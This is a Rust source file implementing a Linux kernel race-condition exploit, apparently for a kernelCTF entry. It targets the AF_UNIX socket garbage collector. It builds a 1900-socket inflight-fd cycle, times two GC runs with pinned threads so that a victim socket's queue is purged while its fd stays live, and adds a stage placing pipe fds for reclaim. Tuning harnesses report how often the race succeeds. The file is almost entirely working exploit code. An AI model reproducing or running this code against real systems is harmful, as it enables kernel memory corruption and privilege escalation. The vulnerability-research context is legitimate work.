//! Port of the official kernelCTF exp533 race structure for EK-53361
//! (documentation and race ordering studied from the public submission; this
//! is an independent Rust implementation, not a copy).
//!
//! Topology: a STREAM socketpair victim V; a chain of NUM_DUMMY DGRAM
//! socketpairs.  Edges (inflight fds) form the cycle
//!
//!     V -> chain[0] -> chain[1] -> ... -> chain[N-1] (receiver) -> V
//!
//! so Tarjan's DFS starts at V and reaches the receiver last.  All sockets
//! except the receiver are closed, leaving only inflight references.
//!
//! Race: gc_thread triggers a first GC, the kworker starts it and clears the
//! work PENDING bit; recv_thread then queues a second GC work while the first
//! is still running, so the second one runs with gc_in_progress == false.
//! After the first GC releases unix_gc_lock (sync via send_fd), recv_thread
//! waits gc_delay, peeks the receiver (get_file(victim) - V was already
//! checked dead), closes the receiver, and the second GC then purges V's
//! receive queue while a userspace fd to V exists.

use crate::ffi::*;
use std::os::raw::c_int;
use std::sync::atomic::{AtomicI32, AtomicUsize, Ordering};
use std::sync::Arc;

pub const NUM_DUMMY: usize = 1900;

fn rng_next(state: &mut u64) -> u64 {
    let mut x = *state;
    x ^= x << 13;
    x ^= x >> 7;
    x ^= x << 17;
    *state = x;
    x
}

fn trigger_gc() {
    let s = unsafe { socket(AF_UNIX, SOCK_STREAM, 0) };
    if s >= 0 {
        unsafe {
            close(s);
        }
    }
}

fn sync_unix_gc_lock() {
    let mut sv = [0i32; 2];
    if unsafe { socketpair(AF_UNIX, SOCK_STREAM, 0, sv.as_mut_ptr()) } == 0 {
        // unix_add_edges() takes unix_gc_lock: blocks until __unix_gc() ends.
        let _ = send_data_fds(sv[0], b"X", &[sv[0]]);
        unsafe {
            close(sv[0]);
            close(sv[1]);
        }
    }
}

struct Bar {
    n: AtomicUsize,
}

impl Bar {
    fn wait(&self) {
        self.n.fetch_add(1, Ordering::SeqCst);
        while self.n.load(Ordering::SeqCst) < 2 {
            std::hint::spin_loop();
        }
    }
}

struct Ctx {
    receiver: AtomicI32,
    victim: AtomicI32,
    gc_delay: u64,
    kw_delay: u64,
    bar: Bar,
    got: AtomicUsize,
}

/// Send the official OOB sandwich: N normal skbs on a separate pair, one
/// MSG_OOB byte on the victim peer, N more normal skbs.
fn send_oob_sandwiched(victim_peer: c_int, n: usize) {
    let mut sv = [0i32; 2];
    if unsafe { socketpair(AF_UNIX, SOCK_STREAM, 0, sv.as_mut_ptr()) } != 0 {
        return;
    }
    let mut b = b'X';
    for _ in 0..n {
        unsafe {
            let _ = send(sv[1], &mut b as *mut u8 as *mut std::os::raw::c_void, 1, 0);
        }
    }
    unsafe {
        let _ = send(
            victim_peer,
            &mut b as *mut u8 as *mut std::os::raw::c_void,
            1,
            MSG_OOB,
        );
    }
    for _ in 0..n {
        unsafe {
            let _ = send(sv[1], &mut b as *mut u8 as *mut std::os::raw::c_void, 1, 0);
        }
    }
    unsafe {
        close(sv[0]);
        close(sv[1]);
    }
}

/// Build the cycle.  Returns (receiver_fd, victim_peer_fd) or None.
pub fn prepare() -> Option<(c_int, c_int)> {
    prepare_oob(false)
}

pub fn prepare_oob(oob: bool) -> Option<(c_int, c_int)> {
    let mut vp = [0i32; 2];
    if unsafe { socketpair(AF_UNIX, SOCK_STREAM, 0, vp.as_mut_ptr()) } != 0 {
        return None;
    }
    let victim_sock = vp[0];
    if oob {
        send_oob_sandwiched(vp[1], 16);
    }
    let mut chain: Vec<[i32; 2]> = Vec::with_capacity(NUM_DUMMY);
    for _ in 0..NUM_DUMMY {
        let mut sv = [0i32; 2];
        if unsafe { socketpair(AF_UNIX, SOCK_DGRAM, 0, sv.as_mut_ptr()) } != 0 {
            unsafe {
                close(vp[0]);
                close(vp[1]);
            }
            for c in &chain {
                unsafe {
                    close(c[0]);
                    close(c[1]);
                }
            }
            return None;
        }
        chain.push(sv);
    }
    let mut ok = send_data_fds(chain[0][1], b"X", &[victim_sock]);
    ok = ok && send_data_fds(chain[NUM_DUMMY - 1][1], b"X", &[victim_sock]);
    for i in 0..NUM_DUMMY - 1 {
        if !ok {
            break;
        }
        ok = send_data_fds(chain[i + 1][1], b"X", &[chain[i][0]]);
    }
    ok = ok && send_data_fds(vp[1], b"X", &[chain[NUM_DUMMY - 1][0]]);
    if !ok {
        unsafe {
            close(vp[0]);
            close(vp[1]);
        }
        for c in &chain {
            unsafe {
                close(c[0]);
                close(c[1]);
            }
        }
        return None;
    }
    for c in &chain {
        unsafe {
            close(c[1]);
        }
    }
    for i in 0..NUM_DUMMY - 1 {
        unsafe {
            close(chain[i][0]);
        }
    }
    unsafe {
        close(victim_sock);
    }
    Some((chain[NUM_DUMMY - 1][0], vp[1]))
}

fn gc_thread(c: Arc<Ctx>) {
    pin_cpu(0);
    c.bar.wait();
    trigger_gc();
    unsafe {
        let _ = sched_yield();
    }
}

fn recv_thread(c: Arc<Ctx>) {
    pin_cpu(1);
    c.bar.wait();
    // wait for the workqueue to clear PENDING (first __unix_gc entered)
    busywait_ns(c.kw_delay as i64);
    trigger_gc();
    sync_unix_gc_lock();
    busywait_ns(c.gc_delay as i64);
    let victim = recv_fd(c.receiver.load(Ordering::Relaxed), MSG_PEEK | MSG_DONTWAIT);
    if victim >= 0 {
        c.victim.store(victim, Ordering::Relaxed);
        if recv_single_byte_peek(victim) < 0 {
            c.got.store(1, Ordering::Release);
        }
    }
    unsafe {
        close(c.receiver.load(Ordering::Relaxed));
    }
    sync_unix_gc_lock();
    // Check again after the second GC completed.
    if c.victim.load(Ordering::Relaxed) >= 0 && recv_single_byte_peek(c.victim.load(Ordering::Relaxed)) < 0 {
        c.got.store(1, Ordering::Release);
    }
}

fn recv_single_byte_peek(fd: c_int) -> isize {
    let mut b = 0u8;
    unsafe { recv(fd, &mut b as *mut u8 as *mut std::os::raw::c_void, 1, MSG_PEEK | MSG_DONTWAIT) }
}

/// One race attempt.  Returns true when the victim queue was purged.
pub fn attempt(gc_delay: u64) -> bool {
    attempt_kw(gc_delay, 15_000)
}

pub fn attempt_kw(gc_delay: u64, kw_delay: u64) -> bool {
    attempt_kw_oob(gc_delay, kw_delay, false)
}

pub fn attempt_kw_oob(gc_delay: u64, kw_delay: u64, oob: bool) -> bool {
    let (receiver, peer) = match prepare_oob(oob) {
        Some(x) => x,
        None => return false,
    };
    let c = Arc::new(Ctx {
        receiver: AtomicI32::new(receiver),
        victim: AtomicI32::new(-1),
        gc_delay,
        kw_delay,
        bar: Bar {
            n: AtomicUsize::new(0),
        },
        got: AtomicUsize::new(0),
    });
    let c1 = c.clone();
    let h1 = std::thread::spawn(move || gc_thread(c1));
    let c2 = c.clone();
    let h2 = std::thread::spawn(move || recv_thread(c2));
    let _ = h1.join();
    let _ = h2.join();
    let v = c.victim.load(Ordering::Relaxed);
    if v >= 0 {
        unsafe {
            close(v);
        }
    }
    unsafe {
        close(peer);
    }
    c.got.load(Ordering::Acquire) != 0
}

pub fn offrace(args: &[String]) {
    raise_nofile(20_000);
    let mut attempts = 10u64;
    let mut kw_delay = 15_000u64;
    let mut rand_mode = false;
    let mut oob = false;
    let mut delays: Vec<u64> = vec![5_000, 10_000, 15_000, 20_000];
    let mut i = 0;
    while i + 1 < args.len() {
        match args[i].as_str() {
            "--attempts" => attempts = args[i + 1].parse().unwrap_or(attempts),
            "--kw-delay" => kw_delay = args[i + 1].parse().unwrap_or(kw_delay),
            "--rand" => rand_mode = args[i + 1].parse::<u64>().unwrap_or(0) != 0,
            "--oob" => oob = args[i + 1].parse::<u64>().unwrap_or(0) != 0,
            "--delays" => {
                delays = args[i + 1]
                    .split(',')
                    .filter_map(|x| x.parse().ok())
                    .collect()
            }
            _ => {}
        }
        i += 1;
    }
    println!("[offrace] chain={NUM_DUMMY} attempts/delay={attempts} kw_delay={kw_delay} rand={rand_mode} delays={delays:?}");
    if rand_mode {
        let mut seed = {
            let t = mono_ns() as u64;
            if t == 0 { 0x9e3779b97f4a7c15 } else { t }
        };
        let mut hit = 0u64;
        for _ in 0..attempts {
            let gc = 4_000 + rng_next(&mut seed) % 36_000;
            let kw = 2_000 + rng_next(&mut seed) % 8_000;
            if attempt_kw_oob(gc, kw, oob) {
                hit += 1;
            }
        }
        println!("[offrace] rand gc=4k..40k kw=2k..10k oob={oob} triggered={hit}/{attempts}");
        return;
    }
    for &d in &delays {
        let mut hit = 0u64;
        for _ in 0..attempts {
            if attempt_kw_oob(d, kw_delay, oob) {
                hit += 1;
            }
        }
        println!("[offrace] delay_ns={d} triggered={hit}/{attempts}");
    }
}

// ── Step 2.3: target skb (data + pipe fds) vs the purge ────────────────

use std::os::raw::c_void;

struct Ctx2 {
    receiver: AtomicI32,
    victim: AtomicI32,
    gc_delay: u64,
    kw_delay: u64,
    peek_delay: u64,
    npipes: usize,
    bar: Bar,
    purged: AtomicUsize,
    fdcount: AtomicI32,
    err: AtomicI32,
}

/// Build victim pair + target message (data 0x42 + pipe fds) first in the
/// victim's receive queue, then the 1900-socket cycle.
fn prepare_with_target(npipes: usize) -> Option<(c_int, c_int, Vec<[c_int; 2]>)> {
    let mut vp = [0i32; 2];
    if unsafe { socketpair(AF_UNIX, SOCK_STREAM, 0, vp.as_mut_ptr()) } != 0 {
        return None;
    }
    let victim_sock = vp[0];
    let mut pipes: Vec<[c_int; 2]> = Vec::with_capacity(npipes);
    let mut pipe_fds: Vec<c_int> = Vec::with_capacity(npipes);
    for _ in 0..npipes {
        let mut p = [0i32; 2];
        if unsafe { pipe(p.as_mut_ptr()) } != 0 {
            unsafe {
                close(vp[0]);
                close(vp[1]);
            }
            for q in &pipes {
                unsafe {
                    close(q[0]);
                    close(q[1]);
                }
            }
            return None;
        }
        pipes.push(p);
        pipe_fds.push(p[1]);
    }
    // Target skb first in the victim's receive queue.
    let data = [0x42u8; 2048];
    let ok = send_data_fds(vp[1], &data, &pipe_fds);
    if !ok {
        unsafe {
            close(vp[0]);
            close(vp[1]);
        }
        for q in &pipes {
            unsafe {
                close(q[0]);
                close(q[1]);
            }
        }
        return None;
    }
    // Cycle: victim -> chain[0] -> ... -> chain[N-1](receiver) -> victim
    let mut chain: Vec<[i32; 2]> = Vec::with_capacity(NUM_DUMMY);
    for _ in 0..NUM_DUMMY {
        let mut sv = [0i32; 2];
        if unsafe { socketpair(AF_UNIX, SOCK_DGRAM, 0, sv.as_mut_ptr()) } != 0 {
            unsafe {
                close(vp[0]);
                close(vp[1]);
            }
            for q in &pipes {
                unsafe {
                    close(q[0]);
                    close(q[1]);
                }
            }
            for c in &chain {
                unsafe {
                    close(c[0]);
                    close(c[1]);
                }
            }
            return None;
        }
        chain.push(sv);
    }
    let mut ok = send_data_fds(chain[0][1], b"X", &[victim_sock]);
    ok = ok && send_data_fds(chain[NUM_DUMMY - 1][1], b"X", &[victim_sock]);
    for i in 0..NUM_DUMMY - 1 {
        if !ok {
            break;
        }
        ok = send_data_fds(chain[i + 1][1], b"X", &[chain[i][0]]);
    }
    ok = ok && send_data_fds(vp[1], b"X", &[chain[NUM_DUMMY - 1][0]]);
    if !ok {
        unsafe {
            close(vp[0]);
            close(vp[1]);
        }
        for q in &pipes {
            unsafe {
                close(q[0]);
                close(q[1]);
            }
        }
        for c in &chain {
            unsafe {
                close(c[0]);
                close(c[1]);
            }
        }
        return None;
    }
    for c in &chain {
        unsafe {
            close(c[1]);
        }
    }
    for i in 0..NUM_DUMMY - 1 {
        unsafe {
            close(chain[i][0]);
        }
    }
    unsafe {
        close(victim_sock);
    }
    Some((chain[NUM_DUMMY - 1][0], vp[1], pipes))
}

/// MSG_PEEK the victim, returning the SCM_RIGHTS fd count (and errno).
fn peek_victim_fds(victim: c_int, max_fds: usize) -> (i32, i32) {
    let mut data = [0u8; 1];
    let mut iov = Iovec {
        base: data.as_mut_ptr() as *mut c_void,
        len: 1,
    };
    let mut control = vec![0u8; cmsg_space(max_fds * 4)];
    let mut msg = Msghdr {
        name: std::ptr::null_mut(),
        namelen: 0,
        iov: &mut iov,
        iovlen: 1,
        control: control.as_mut_ptr() as *mut c_void,
        controllen: control.len(),
        flags: 0,
    };
    let n = unsafe { recvmsg(victim, &mut msg, MSG_PEEK | MSG_DONTWAIT) };
    if n < 0 {
        return (0, std::io::Error::last_os_error().raw_os_error().unwrap_or(0));
    }
    if msg.controllen < 16 {
        return (0, 0);
    }
    unsafe {
        let c = control.as_ptr() as *const Cmsghdr;
        if (*c).level != SOL_SOCKET || (*c).typ != SCM_RIGHTS || (*c).len < 20 {
            return (0, 0);
        }
        let count = (((*c).len - 16) / 4).min(max_fds) as i32;
        let p = control.as_ptr().add(16) as *const i32;
        for i in 0..count as usize {
            let fd = *p.add(i);
            if fd >= 0 {
                close(fd);
            }
        }
        (count, 0)
    }
}

fn gc_thread2(c: Arc<Ctx2>) {
    pin_cpu(0);
    c.bar.wait();
    trigger_gc();
    unsafe {
        let _ = sched_yield();
    }
}

fn recv_thread2(c: Arc<Ctx2>) {
    pin_cpu(1);
    c.bar.wait();
    busywait_ns(c.kw_delay as i64);
    trigger_gc();
    sync_unix_gc_lock();
    busywait_ns(c.gc_delay as i64);
    let victim = recv_fd(c.receiver.load(Ordering::Relaxed), MSG_PEEK | MSG_DONTWAIT);
    if victim >= 0 {
        c.victim.store(victim, Ordering::Relaxed);
        unsafe {
            close(c.receiver.load(Ordering::Relaxed));
        }
        if c.peek_delay > 0 {
            busywait_ns(c.peek_delay as i64);
        }
        let (n, e) = peek_victim_fds(victim, c.npipes);
        c.fdcount.store(n, Ordering::Release);
        c.err.store(e, Ordering::Release);
    } else {
        unsafe {
            close(c.receiver.load(Ordering::Relaxed));
        }
    }
    sync_unix_gc_lock();
    if c.victim.load(Ordering::Relaxed) >= 0
        && recv_single_byte_peek(c.victim.load(Ordering::Relaxed)) < 0
    {
        c.purged.store(1, Ordering::Release);
    }
}

fn attempt2(gc_delay: u64, peek_delay: u64, npipes: usize) -> (bool, i32, i32) {
    attempt2_kw(gc_delay, 15_000, peek_delay, npipes)
}

fn attempt2_kw(gc_delay: u64, kw_delay: u64, peek_delay: u64, npipes: usize) -> (bool, i32, i32) {
    let (receiver, peer, pipes) = match prepare_with_target(npipes) {
        Some(x) => x,
        None => return (false, 0, -1),
    };
    let c = Arc::new(Ctx2 {
        receiver: AtomicI32::new(receiver),
        victim: AtomicI32::new(-1),
        gc_delay,
        kw_delay,
        peek_delay,
        npipes,
        bar: Bar {
            n: AtomicUsize::new(0),
        },
        purged: AtomicUsize::new(0),
        fdcount: AtomicI32::new(0),
        err: AtomicI32::new(0),
    });
    let c1 = c.clone();
    let h1 = std::thread::spawn(move || gc_thread2(c1));
    let c2 = c.clone();
    let h2 = std::thread::spawn(move || recv_thread2(c2));
    let _ = h1.join();
    let _ = h2.join();
    let v = c.victim.load(Ordering::Relaxed);
    if v >= 0 {
        unsafe {
            close(v);
        }
    }
    unsafe {
        close(peer);
    }
    for q in &pipes {
        unsafe {
            close(q[0]);
            close(q[1]);
        }
    }
    (
        c.purged.load(Ordering::Acquire) != 0,
        c.fdcount.load(Ordering::Acquire),
        c.err.load(Ordering::Acquire),
    )
}

pub fn offrace2(args: &[String]) {
    raise_nofile(20_000);
    let mut attempts = 5u64;
    let mut gc_delay = 15_000u64;
    let mut kw_delay = 15_000u64;
    let mut peek_delays: Vec<u64> = vec![0, 2_000, 5_000, 10_000];
    let mut npipes = 251usize;
    let mut rand_mode = false;
    let mut oob = false;
    let mut i = 0;
    while i + 1 < args.len() {
        match args[i].as_str() {
            "--attempts" => attempts = args[i + 1].parse().unwrap_or(attempts),
            "--gc-delay" => gc_delay = args[i + 1].parse().unwrap_or(gc_delay),
            "--kw-delay" => kw_delay = args[i + 1].parse().unwrap_or(kw_delay),
            "--pipes" => npipes = args[i + 1].parse().unwrap_or(npipes),
            "--rand" => rand_mode = args[i + 1].parse::<u64>().unwrap_or(0) != 0,
            "--oob" => oob = args[i + 1].parse::<u64>().unwrap_or(0) != 0,
            "--peek-delays" => {
                peek_delays = args[i + 1]
                    .split(',')
                    .filter_map(|x| x.parse().ok())
                    .collect()
            }
            _ => {}
        }
        i += 1;
    }
    println!(
        "[offrace2] chain={NUM_DUMMY} pipes={npipes} kw_delay={kw_delay} gc_delay={gc_delay} attempts/delay={attempts} peek_delays={peek_delays:?}"
    );
    if rand_mode {
        let mut seed = {
            let t = mono_ns() as u64;
            if t == 0 { 0x9e3779b97f4a7c15 } else { t }
        };
        let mut purged = 0u64;
        let mut got = 0u64;
        for _ in 0..attempts {
            let gc = 4_000 + rng_next(&mut seed) % 36_000;
            let kw = 2_000 + rng_next(&mut seed) % 8_000;
            let pd = rng_next(&mut seed) % 20_000;
            let (p, n, _e) = attempt2_kw(gc, kw, pd, npipes);
            if p {
                purged += 1;
            }
            if n > 0 {
                got += 1;
            }
        }
        let _ = oob;
        println!("[offrace2] rand gc=4k..40k kw=2k..10k peek=0..20k purged={purged}/{attempts} peek_fds>0={got}/{attempts}");
        return;
    }
    for &pd in &peek_delays {
        let mut purged = 0u64;
        let mut got = 0u64;
        let mut maxfds = 0i32;
        for _ in 0..attempts {
            let (p, n, _e) = attempt2_kw(gc_delay, kw_delay, pd, npipes);
            if p {
                purged += 1;
            }
            if n > 0 {
                got += 1;
                if n > maxfds {
                    maxfds = n;
                }
            }
        }
        println!(
            "[offrace2] peek_delay={pd} purged={purged}/{attempts} peek_fds>0={got}/{attempts} max_fds={maxfds}"
        );
    }
}
